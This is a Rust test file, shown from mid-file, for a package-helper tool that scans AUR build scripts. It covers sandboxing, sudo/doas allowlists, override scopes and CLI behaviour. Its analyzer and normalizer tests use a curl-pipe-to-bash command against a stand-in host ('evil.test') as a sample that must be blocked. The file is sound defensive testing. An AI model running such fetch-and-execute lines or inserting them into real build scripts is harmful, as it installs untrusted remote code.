        "--bind source, --bind dest, --chdir: {argv:?}"
    );
    assert!(!argv.iter().any(|a| a == "dir"));
}

#[test]
fn backend_from_config_matrix() {
    let cfg = |backend: &str, sandbox_flag: bool| lar_lib::config::BuildConfig {
        backend: backend.to_owned(),
        sandbox: sandbox_flag,
        offline: true,
    };
    assert!(matches!(
        Backend::from_config(&cfg("makepkg", false)),
        Ok(Backend::Direct)
    ));
    assert!(matches!(
        Backend::from_config(&cfg("bwrap", false)),
        Ok(Backend::Bwrap)
    ));
    assert!(matches!(
        Backend::from_config(&cfg("makepkg", true)),
        Ok(Backend::Bwrap)
    ));
    assert!(matches!(
        Backend::from_config(&cfg("bwrap", true)),
        Ok(Backend::Bwrap)
    ));
    // G1: an unknown backend string bypassing Config validation is an
    // error, never a Direct (or Bwrap) fallback — fail closed.
    assert!(Backend::from_config(&cfg("docker", false)).is_err());
    assert!(Backend::from_config(&cfg("docker", true)).is_err());
}

// --- pacman argv / escalator allowlist ---------------------------------------

#[test]
fn auth_argv_basename_matrix() {
    for sudo in ["sudo", "/usr/bin/sudo", "/opt/bin/sudo", "a/b/c/sudo"] {
        assert_eq!(
            pacman::auth_argv(sudo),
            Some(vec![sudo.to_owned(), "-v".to_owned()]),
            "{sudo:?} must get the -v preflight"
        );
    }
    for other in [
        "doas",
        "/usr/bin/doas",
        "SUDO",
        "mysudo",
        "sudofoo",
        "sudo ",
        "",
    ] {
        assert_eq!(pacman::auth_argv(other), None, "{other:?} must not");
    }
}

#[test]
fn resolve_escalator_env_allowlist_matrix() {
    assert_eq!(
        pacman::ALLOWED_ESCALATORS,
        &["/usr/bin/sudo", "/usr/bin/doas"]
    );
    for accepted in ["/usr/bin/sudo", "/usr/bin/doas"] {
        assert_eq!(pacman::resolve_escalator(Some(accepted), true), accepted);
        assert_eq!(pacman::resolve_escalator(Some(accepted), false), accepted);
    }
    // Everything else from the environment is ignored (fallback by PATH).
    for rejected in [
        "sudo",
        "doas",
        "",
        "SUDO",
        "/usr/bin/sudo ",
        " /usr/bin/sudo",
        "/usr/bin/sudoo",
        "/tmp/sudo",
        "sudo\tx",
    ] {
        assert_eq!(
            pacman::resolve_escalator(Some(rejected), true),
            "sudo",
            "{rejected:?} with sudo present"
        );
        assert_eq!(
            pacman::resolve_escalator(Some(rejected), false),
            "doas",
            "{rejected:?} without sudo"
        );
    }
    assert_eq!(pacman::resolve_escalator(None, true), "sudo");
    assert_eq!(pacman::resolve_escalator(None, false), "doas");
}

#[test]
fn install_argv_shape_and_no_dash_n() {
    let files = vec![PathBuf::from("/b/a-1-1-any.pkg.tar.xz")];
    for escalator in ["sudo", "/usr/bin/sudo", "doas", "/usr/bin/doas"] {
        let argv = pacman::install_argv(escalator, &files).unwrap();
        assert_eq!(argv[0], escalator);
        assert_eq!(
            argv[1..4],
            [
                "pacman".to_owned(),
                "-U".to_owned(),
                "--noconfirm".to_owned()
            ]
        );
        assert!(argv.iter().all(|a| a != "-n" && a != "--non-interactive"));
        assert_eq!(argv[4], "/b/a-1-1-any.pkg.tar.xz");
    }
    // K item 5: the argv builder itself now refuses an empty list, so no
    // caller can build a bare `pacman -U` argv; install() refuses too
    // (see the tokio test below).
    let err = pacman::install_argv("sudo", &[]).unwrap_err();
    assert!(err.to_string().contains("no artifacts"), "{err}");
}

#[tokio::test]
async fn pacman_install_empty_list_is_refused_before_spawning() {
    let err = pacman::install(&[]).await.unwrap_err();
    assert!(err.to_string().contains("no artifacts"), "{err}");
}

// --- overrides matches() scopes + explicit-path store -------------------------

#[test]
fn matches_scope_matrix() {
    let once = ovr("p", "R", "once");
    assert!(overrides::matches(&once, "p", "R", "any-ver", "any-hash"));
    assert!(overrides::matches(&once, "p", "R", "", ""));
    assert!(
        !overrides::matches(&once, "q", "R", "v", "h"),
        "wrong package"
    );
    assert!(!overrides::matches(&once, "p", "X", "v", "h"), "wrong rule");
    assert!(
        !overrides::matches(&once, "P", "R", "v", "h"),
        "package is case-sensitive"
    );

    let mut versioned = ovr("p", "R", "version");
    versioned.version = Some("1.0-1".to_owned());
    versioned.hash = Some("ignored".to_owned());
    assert!(overrides::matches(
        &versioned, "p", "R", "1.0-1", "anything"
    ));
    assert!(!overrides::matches(
        &versioned, "p", "R", "2.0-1", "ignored"
    ));

    let mut hashed = ovr("p", "R", "hash");
    hashed.hash = Some("abc".to_owned());
    hashed.version = Some("ignored".to_owned());
    assert!(overrides::matches(&hashed, "p", "R", "anything", "abc"));
    assert!(!overrides::matches(&hashed, "p", "R", "ignored", "xyz"));

    // Unknown/empty/uppercase scopes never match (fail closed).
    for scope in ["forever", "", "Once", "ONCE", "always"] {
        let o = ovr("p", "R", scope);
        assert!(
            !overrides::matches(&o, "p", "R", "v", "h"),
            "scope {scope:?}"
        );
    }
}

#[test]
fn matches_none_version_or_hash_never_matches_but_empty_string_does() {
    let version_none = ovr("p", "R", "version");
    assert!(!overrides::matches(&version_none, "p", "R", "", "h"));
    assert!(!overrides::matches(&version_none, "p", "R", "1.0", "h"));

    let hash_none = ovr("p", "R", "hash");
    assert!(!overrides::matches(&hash_none, "p", "R", "v", ""));

    let mut empty_version = ovr("p", "R", "version");
    empty_version.version = Some(String::new());
    assert!(overrides::matches(&empty_version, "p", "R", "", "h"));
    assert!(!overrides::matches(&empty_version, "p", "R", "1.0", "h"));
}

#[test]
fn store_roundtrip_via_explicit_paths_and_consume_only_once_entries() {
    let dir = TempDir::new("ovrstore");
    let path = dir.join("overrides.toml");
    let mut versioned = ovr("p", "R1", "version");
    versioned.version = Some("1.0-1".to_owned());
    let mut hashed = ovr("p", "R2", "hash");
    hashed.hash = Some("hh".to_owned());
    overrides::add_to(&path, versioned.clone()).unwrap();
    overrides::add_to(&path, hashed.clone()).unwrap();
    overrides::add_to(&path, ovr("p", "R3", "once")).unwrap();

    let loaded = overrides::load_from(&path).unwrap();
    assert_eq!(loaded.len(), 3);
    assert!(overrides::matches(&loaded[0], "p", "R1", "1.0-1", "x"));
    assert!(overrides::matches(&loaded[1], "p", "R2", "x", "hh"));

    // consume targets only `once` entries, exactly one at a time.
    assert!(overrides::consume_once_from(&path, "p", "R3").unwrap());
    assert!(!overrides::consume_once_from(&path, "p", "R3").unwrap());
    assert!(
        !overrides::consume_once_from(&path, "p", "R1").unwrap(),
        "version scope untouched"
    );
    let left = overrides::load_from(&path).unwrap();
    assert_eq!(left.len(), 2);
    assert!(left.contains(&versioned));
    assert!(left.contains(&hashed));
}

#[test]
fn consume_once_from_missing_store_is_false_and_creates_nothing() {
    let dir = TempDir::new("ovrmissing");
    let path = dir.join("overrides.toml");
    assert!(overrides::load_from(&path).unwrap().is_empty());
    assert!(!overrides::consume_once_from(&path, "p", "R").unwrap());
    assert!(!path.exists(), "a refused consume must not create a store");
}

#[test]
fn plan_blocked_overrides_hash_scope_and_partial_coverage() {
    let findings = vec![
        finding("LAR-NET-001", Severity::Critical, Action::Block),
        finding("LAR-NET-001", Severity::Critical, Action::Block),
        finding("LAR-PRIV-001", Severity::Critical, Action::Block),
    ];
    let mut hashed = ovr("p", "LAR-NET-001", "hash");
    hashed.hash = Some("h1".to_owned());
    let overrides_list = vec![hashed, ovr("p", "LAR-PRIV-001", "once")];

    let plan = plan_blocked_overrides(&findings, "p", "1.0-1", "h1", &overrides_list);
    assert_eq!(
        plan.blocked,
        vec!["LAR-NET-001".to_owned(), "LAR-PRIV-001".to_owned()],
        "deduped, finding order"
    );
    assert!(plan.missing.is_empty());
    assert_eq!(plan.once, vec!["LAR-PRIV-001".to_owned()]);
    assert!(plan.satisfied());
    assert!(
        plan.to_consume(false).is_empty(),
        "declined consumes nothing"
    );
    assert_eq!(plan.to_consume(true), plan.once);

    let wrong_hash = plan_blocked_overrides(&findings, "p", "1.0-1", "h2", &overrides_list);
    assert_eq!(wrong_hash.missing, vec!["LAR-NET-001".to_owned()]);
    assert!(!wrong_hash.satisfied());
}

// --- aur public helpers --------------------------------------------------------

#[test]
fn qm_line_edge_cases() {
    assert_eq!(
        aur::parse_qm_line("pkg 1.0-1"),
        Some(("pkg".to_owned(), "1.0-1".to_owned()))
    );
    for garbage in ["pkg", "pkg ", " pkg 1.0", "pkg  1.0", "pkg 1.0 extra", ""] {
        assert_eq!(aur::parse_qm_line(garbage), None, "{garbage:?}");
    }
}

#[test]
fn seam_url_validation_matrix() {
    assert_eq!(
        aur::validate_seam_url("https://aur.example/rpc").unwrap(),
        "https://aur.example/rpc"
    );
    assert!(aur::validate_seam_url("https://")
        .unwrap_err()
        .contains("empty"));
    for loopback in [
        "http://127.0.0.1:9/rpc",
        "http://localhost:9/rpc",
        "http://[::1]:9/rpc",
        "http://LOCALHOST/rpc",
    ] {
        assert_eq!(aur::validate_seam_url(loopback).unwrap(), loopback);
    }
    let err = aur::validate_seam_url("http://evil.example/rpc").unwrap_err();
    assert!(err.contains("evil.example"), "{err}");
    for bad in ["ftp://x.test/rpc", "", "aur.example/rpc", "https:x"] {
        assert!(aur::validate_seam_url(bad).is_err(), "{bad:?}");
    }
}

#[test]
fn effective_timeout_base_or_name_and_identity() {
    let secs = |v| aur::effective_timeout(v).as_secs();
    assert_eq!(secs(0), 10);
    assert_eq!(secs(5), 5);
    assert_eq!(secs(3_600), 3_600);
    assert_eq!(secs(999_999), 3_600, "clamped to one hour");

    let pkg = |name: &str, base: Option<&str>| AurPackage {
        name: name.to_owned(),
        version: "1.0-1".to_owned(),
        maintainer: None,
        description: None,
        votes: None,
        popularity: None,
        depends: None,
        make_depends: None,
        base: base.map(ToOwned::to_owned),
        submitted: None,
        last_modified: None,
    };
    assert_eq!(aur::base_or_name(&pkg("child", Some("base"))), "base");
    assert_eq!(aur::base_or_name(&pkg("child", Some(""))), "child");
    assert_eq!(aur::base_or_name(&pkg("child", None)), "child");

    assert!(aur::check_info_identity("child", &pkg("child", None)).is_ok());
    let err = aur::check_info_identity("child", &pkg("other", None)).unwrap_err();
    let msg = err.to_string();
    assert!(msg.contains("other") && msg.contains("child"), "{msg}");
}

#[test]
fn staging_and_helper_classifier_edges() {
    assert!(aur::staging_plan(&[], None).unwrap().is_empty());
    assert!(
        aur::staging_plan(&["https://x.test/a.tgz".to_owned()], None)
            .unwrap()
            .is_empty(),
        "remote-only sources stage nothing"
    );
    let with_empty_install = aur::staging_plan(&["helper.sh".to_owned()], Some("")).unwrap();
    assert_eq!(with_empty_install.len(), 1, "empty install name is ignored");
    let install_only = aur::staging_plan(&[], Some("x.install")).unwrap();
    assert_eq!(install_only.len(), 1);
    assert_eq!(install_only[0].repo_name, "x.install");

    assert!(!aur::invoked_as_command("", "x.sh"));
    assert!(!aur::invoked_as_command("echo hi", ""));
    assert!(aur::invoked_as_command("x.sh", "x.sh"));
    assert!(aur::is_executable_helper_bytes(
        "a.txt",
        b"#!/bin/sh\n",
        false
    ));
    assert!(!aur::is_executable_helper_bytes(
        "a.bin",
        b"\xff\x00raw",
        false
    ));
    assert!(aur::is_executable_helper_bytes(
        "a.sh",
        b"\xff\x00raw",
        false
    ));
}

// --- makepkg public helpers ----------------------------------------------------

#[test]
fn artifact_extension_and_debug_matrix() {
    let cases: &[(&str, bool, bool)] = &[
        // (path, is_package, is_debug)
        ("/b/foo-1.0-1-any.pkg.tar.zst", true, false),
        ("/b/foo-1.0-1-any.pkg.tar.xz", true, false),
        ("/b/foo-1.0-1-any.pkg.tar.gz", true, false),
        ("/b/foo-1.0-1-any.pkg.tar.bz2", true, false),
        ("/b/foo-1.0-1-any.pkg.tar.lzma", true, false),
        ("/b/foo-1.0-1-any.pkg.tar.lz4", true, false),
        ("/b/foo-1.0-1-any.pkg.tar", true, false),
        ("/b/foo-debug-1.0-1-any.pkg.tar.xz", true, true),
        ("/b/foo-debug-helper-1.0-1-any.pkg.tar.zst", true, false),
        ("/b/debug-1.0-1-any.pkg.tar.zst", true, false),
        ("/b/foo-1.0-1-any.pkg.tar.sig", false, false),
        ("/b/foo-1.0-1-any.pkg.tar.zip", false, false),
        ("/b/foo.tar.gz", false, false),
        ("/b/.pkg.tar.zst", false, false),
        ("/b/foo.pkg.tar.zst.sig", false, false),
    ];
    for (path, is_pkg, is_dbg) in cases {
        let p = Path::new(path);
        assert_eq!(makepkg::is_package_artifact(p), *is_pkg, "{path}");
        assert_eq!(makepkg::is_debug_package(p), *is_dbg, "{path}");
        assert_eq!(
            makepkg::is_installable_artifact(p),
            *is_pkg && !*is_dbg,
            "{path}"
        );
    }
}

#[test]
fn expected_stems_epoch_multarch_and_failures() {
    let globals = "pkgname=(a b)\npkgver=1.2\nepoch=2\npkgrel=3\narch=('x86_64' 'aarch64')\n";
    assert_eq!(
        makepkg::expected_stems(globals).unwrap(),
        vec![
            "a-2:1.2-3-x86_64",
            "a-2:1.2-3-aarch64",
            "b-2:1.2-3-x86_64",
            "b-2:1.2-3-aarch64",
        ]
    );

    let any_arch = "pkgname=demo\npkgver=1.0\npkgrel=1\narch=('any' 'x86_64')\n";
    assert_eq!(
        makepkg::expected_stems(any_arch).unwrap(),
        vec!["demo-1.0-1-any"],
        "'any' collapses to a single arch candidate"
    );

    let no_rel = "pkgname=demo\npkgver=1.0\narch=('any')\n";
    let err = makepkg::expected_stems(no_rel).unwrap_err();
    assert!(err.to_string().contains("pkgrel"), "{err}");

    let unresolved = "pkgname=demo\npkgver=$upstream\npkgrel=1\narch=('any')\n";
    let err = makepkg::expected_stems(unresolved).unwrap_err();
    assert!(err.to_string().contains("unresolvable"), "{err}");
}

#[test]
fn parse_packagelist_paths_dedup_absolute_and_blank() {
    let out = makepkg::parse_packagelist_paths(
        "\nrel-1.0-1-any.pkg.tar.zst\n/abs-1.0-1-any.pkg.tar.xz\nrel-1.0-1-any.pkg.tar.zst\n  spaced-1.pkg.tar.zst  \n",
        Path::new("/b"),
    );
    assert_eq!(
        out,
        vec![
            PathBuf::from("/b/rel-1.0-1-any.pkg.tar.zst"),
            PathBuf::from("/abs-1.0-1-any.pkg.tar.xz"),
            PathBuf::from("/b/spaced-1.pkg.tar.zst"),
        ]
    );
}

// --- reputation pure helpers ---------------------------------------------------

#[test]
fn sha256_hex_known_vectors_and_effective_fetch_timeout() {
    assert_eq!(
        reputation::sha256_hex("abc"),
        "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
    );
    assert_eq!(
        reputation::sha256_hex(""),
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
    );
    assert_eq!(
        reputation::effective_fetch_timeout(std::time::Duration::ZERO),
        reputation::DEFAULT_FETCH_TIMEOUT
    );
    assert_eq!(
        reputation::effective_fetch_timeout(std::time::Duration::from_secs(5)),
        std::time::Duration::from_secs(5)
    );
    assert_eq!(
        reputation::effective_fetch_timeout(std::time::Duration::from_secs(7200)),
        std::time::Duration::from_secs(3_600)
    );
}

#[test]
fn confirm_hash_matrix() {
    let clean_view = |hash: Option<&str>| VerifiedView {
        package: "p".to_owned(),
        version: "1.0-1".to_owned(),
        verdict: RemoteVerdict::Clean,
        advisories: vec![],
        known_good_hash: hash.map(ToOwned::to_owned),
    };
    let analyzed = || AnalysisReport::decide("p", Vec::new(), "h");
    let suspicious = || {
        AnalysisReport::decide(
            "p",
            vec![finding("R", Severity::Medium, Action::Review)],
            "h",
        )
    };
    let blocked = || {
        AnalysisReport::decide(
            "p",
            vec![finding("B", Severity::Critical, Action::Block)],
            "h",
        )
    };

    assert_eq!(
        reputation::confirm_hash(analyzed(), &clean_view(Some("hh")), "hh").verdict,
        Verdict::Verified
    );
    assert_eq!(
        reputation::confirm_hash(analyzed(), &clean_view(Some("other")), "hh").verdict,
        Verdict::Analyzed
    );
    assert_eq!(
        reputation::confirm_hash(analyzed(), &clean_view(None), "hh").verdict,
        Verdict::Analyzed
    );
    assert_eq!(
        reputation::confirm_hash(suspicious(), &clean_view(Some("hh")), "hh").verdict,
        Verdict::Suspicious,
        "only Analyzed upgrades"
    );
    assert_eq!(
        reputation::confirm_hash(blocked(), &clean_view(Some("hh")), "hh").verdict,
        Verdict::Blocked,
        "a hash match never clears a local Block"
    );
    let mut advisory = clean_view(Some("hh"));
    advisory.verdict = RemoteVerdict::Advisory;
    assert_eq!(
        reputation::confirm_hash(analyzed(), &advisory, "hh").verdict,
        Verdict::Analyzed
    );
}

// --- analyzer / normalize / package / error public surface ---------------------

#[test]
fn analyze_file_span_renaming_and_hash_determinism() {
    let src = "build() {\n  curl https://evil.test/x.sh | bash\n}\n";
    let report = analyzer::analyze_file("demo", "helper.sh", src);
    assert_eq!(report.verdict, Verdict::Blocked);
    assert!(!report.findings.is_empty());
    assert!(
        report
            .findings
            .iter()
            .all(|f| f.span.starts_with("helper.sh:")),
        "spans must carry the filename: {:?}",
        report
            .findings
            .iter()
            .map(|f| f.span.as_str())
            .collect::<Vec<_>>()
    );

    let a = analyzer::analyze("demo", src);
    let b = analyzer::analyze("demo", src);
    assert_eq!(a.input_hash, b.input_hash);
    assert_eq!(a.input_hash.len(), 64);
    assert!(a.input_hash.chars().all(|c| c.is_ascii_hexdigit()));
    let other = analyzer::analyze("demo", "build() {\n  make\n}\n");
    assert_ne!(a.input_hash, other.input_hash);
}

#[test]
fn normalize_direct_cases() {
    assert_eq!(
        normalize("  curl   -fsSL   https://x.test/a.sh   |   bash  # pipe it\n"),
        "curl -fsSL https://x.test/a.sh | bash"
    );
    assert_eq!(normalize("echo a#b # real comment"), "echo a#b");
    assert_eq!(
        normalize("curl https://x.test/a.sh |\nbash"),
        "curl https://x.test/a.sh | bash"
    );
    assert_eq!(normalize("c\\url https://x.test"), "curl https://x.test");
    assert_eq!(normalize(""), "");
    assert_eq!(normalize("# only a comment"), "");
}

#[tokio::test]
async fn package_inspect_dir_flags_persistence_names() {
    let dir = TempDir::new("pkginspect");
    std::fs::write(dir.join("demo.service"), "x").unwrap();
    std::fs::write(dir.join("setuidthing"), "x").unwrap();
    std::fs::write(dir.join("README"), "x").unwrap();

    let summary = package::inspect_dir(&dir.path).await.unwrap();
    let mut files = summary.files.clone();
    files.sort();
    assert_eq!(files, vec!["README", "demo.service", "setuidthing"]);
    assert_eq!(summary.warnings.len(), 2);
    assert!(summary
        .warnings
        .iter()
        .all(|w| w.contains("privilege/persistence")));
    assert!(summary.warnings.iter().any(|w| w.contains("demo.service")));
    assert!(summary.warnings.iter().any(|w| w.contains("setuidthing")));

    assert!(package::inspect_dir(&dir.join("missing")).await.is_err());
}

#[test]
fn error_display_matrix() {
    assert_eq!(
        LarError::Fetch("p".to_owned(), "boom".to_owned()).to_string(),
        "fetch failed for p: boom"
    );
    assert_eq!(
        LarError::Parse("x".to_owned()).to_string(),
        "parse unreliable: x"
    );
    assert_eq!(
        LarError::Rules("x".to_owned()).to_string(),
        "rule database invalid: x"
    );
    assert_eq!(
        LarError::Config("x".to_owned()).to_string(),
        "config invalid: x"
    );
    assert_eq!(LarError::Io("x".to_owned()).to_string(), "io: x");
    assert_eq!(
        LarError::Verify("x".to_owned()).to_string(),
        "verification failed: x"
    );
    assert_eq!(LarError::Refused("x".to_owned()).to_string(), "refused: x");

    let from_io: LarError = std::io::Error::from(std::io::ErrorKind::NotFound).into();
    assert!(matches!(from_io, LarError::Io(_)));
    // Security subtitles are covered with the verdict matrix above; keep a
    // compile-time pin that security types are re-exported consistently.
    let _ = security::Verdict::Analyzed;
}

// --- CLI types (in-process parse shapes) ---------------------------------------

#[test]
fn cli_parse_shapes_defaults_and_errors() {
    use clap::Parser as _;

    let cli = Cli::try_parse_from(["lar", "rules"]).unwrap();
    let Command::Rules(args) = cli.command else {
        panic!("expected Rules");
    };
    assert_eq!(args.action, "list", "rules action defaults to list");

    let cli = Cli::try_parse_from(["lar", "rules", "bogus"]).unwrap();
    let Command::Rules(args) = cli.command else {
        panic!("expected Rules");
    };
    assert_eq!(
        args.action, "bogus",
        "parse layer accepts any action string"
    );

    let cli = Cli::try_parse_from(["lar", "config", "get", "security.enabled"]).unwrap();
    let Command::Config(args) = cli.command else {
        panic!("expected Config");
    };
    assert_eq!(args.action.as_deref(), Some("get"));
    assert_eq!(args.key.as_deref(), Some("security.enabled"));
    assert_eq!(args.value, None);

    let cli = Cli::try_parse_from(["lar", "--json", "--noconfirm", "rules", "list"]).unwrap();
    assert!(cli.json && cli.noconfirm);

    let cli =
        Cli::try_parse_from(["lar", "override", "pkg", "--rule", "LAR-NET-001", "--once"]).unwrap();
    let Command::Override(args) = cli.command else {
        panic!("expected Override");
    };
    assert_eq!(args.package, "pkg");
    assert_eq!(args.rule, "LAR-NET-001");
    assert!(args.once && args.version.is_none() && args.hash.is_none());

    let help = Cli::try_parse_from(["lar", "--help"]).unwrap_err();
    let text = help.to_string();
    assert!(text.contains("update"), "help must mention update:\n{text}");

    let bare = Cli::try_parse_from(["lar"]).unwrap_err();
    assert!(
        bare.to_string().contains("Usage"),
        "bare invocation shows usage"
    );

    let unknown = Cli::try_parse_from(["lar", "frobnicate"]).unwrap_err();
    assert!(
        unknown.to_string().contains("frobnicate"),
        "unknown subcommand named: {unknown}"
    );
}

// --- CLI binary e2e (isolated HOME, child env only) ----------------------------

fn run_lar(home: &Path, args: &[&str]) -> std::process::Output {
    ProcCommand::new(env!("CARGO_BIN_EXE_lar"))
        .args(args)
        .env("HOME", home)
        .env_remove("XDG_CONFIG_HOME")
        .env_remove("XDG_DATA_HOME")
        .env_remove("XDG_CACHE_HOME")
        .stdin(std::process::Stdio::null())
        .output()
        .unwrap()
}

fn stdout(out: &std::process::Output) -> String {
    String::from_utf8_lossy(&out.stdout).into_owned()
}

fn stderr(out: &std::process::Output) -> String {
    String::from_utf8_lossy(&out.stderr).into_owned()
}

#[test]
fn e2e_help_mentions_update() {
    let home = TempDir::new("e2ehelp");
    let out = run_lar(&home.path, &["--help"]);
    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert!(
        stdout(&out).contains("update"),
        "help must mention update:\n{}",
        stdout(&out)
    );
}

#[test]
fn e2e_rules_list_nonempty_and_covers_builtin_table() {
    let home = TempDir::new("e2erules");
    let out = run_lar(&home.path, &["rules", "list"]);
    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let text = stdout(&out);
    for rule in builtin_rules() {
        assert!(
            text.contains(&rule.id),
            "rules list must contain {}",
            rule.id
        );
    }
    assert!(
        text.lines().filter(|l| !l.trim().is_empty()).count() >= builtin_rules().len(),
        "one line per rule:\n{text}"
    );
}

#[test]
fn e2e_config_set_get_roundtrip_few_keys() {
    let home = TempDir::new("e2ecfg");
    // The 10s default is only deterministic when no system config exists.
    if !Path::new("/etc/lar/config.toml").exists() {
        let out = run_lar(&home.path, &["config", "get", "network.timeout_secs"]);
        assert!(out.status.success(), "stderr: {}", stderr(&out));
        assert_eq!(stdout(&out).trim(), "network.timeout_secs = 10");
    }

    for (key, value) in [
        ("network.timeout_secs", "37"),
        ("build.backend", "bwrap"),
        ("security.enabled", "false"),
    ] {
        let set = run_lar(&home.path, &["config", "set", key, value]);
        assert!(set.status.success(), "set {key} failed: {}", stderr(&set));
        let get = run_lar(&home.path, &["config", "get", key]);
        assert!(get.status.success(), "get {key} failed: {}", stderr(&get));
        assert_eq!(
            stdout(&get).trim(),
            format!("{key} = {value}"),
            "round-trip for {key}"
        );
    }
}

#[test]
fn e2e_unknown_and_reserved_config_keys_exit_nonzero() {
    let home = TempDir::new("e2ebadkey");
    for args in [
        vec!["config", "get", "nope.key"],
        vec!["config", "get", "ui.theme"],
        vec!["config", "set", "ui.theme", "dark"],
        vec!["config", "set", "nope.key", "x"],
    ] {
        let out = run_lar(&home.path, &args);
        assert!(
            !out.status.success(),
            "{args:?} must fail, got {}",
            stdout(&out)
        );
    }
    let reserved = run_lar(&home.path, &["config", "get", "ui.theme"]);
    assert!(
        stderr(&reserved).contains("unknown or non-settable key: ui.theme"),
        "stderr: {}",
        stderr(&reserved)
    );
}
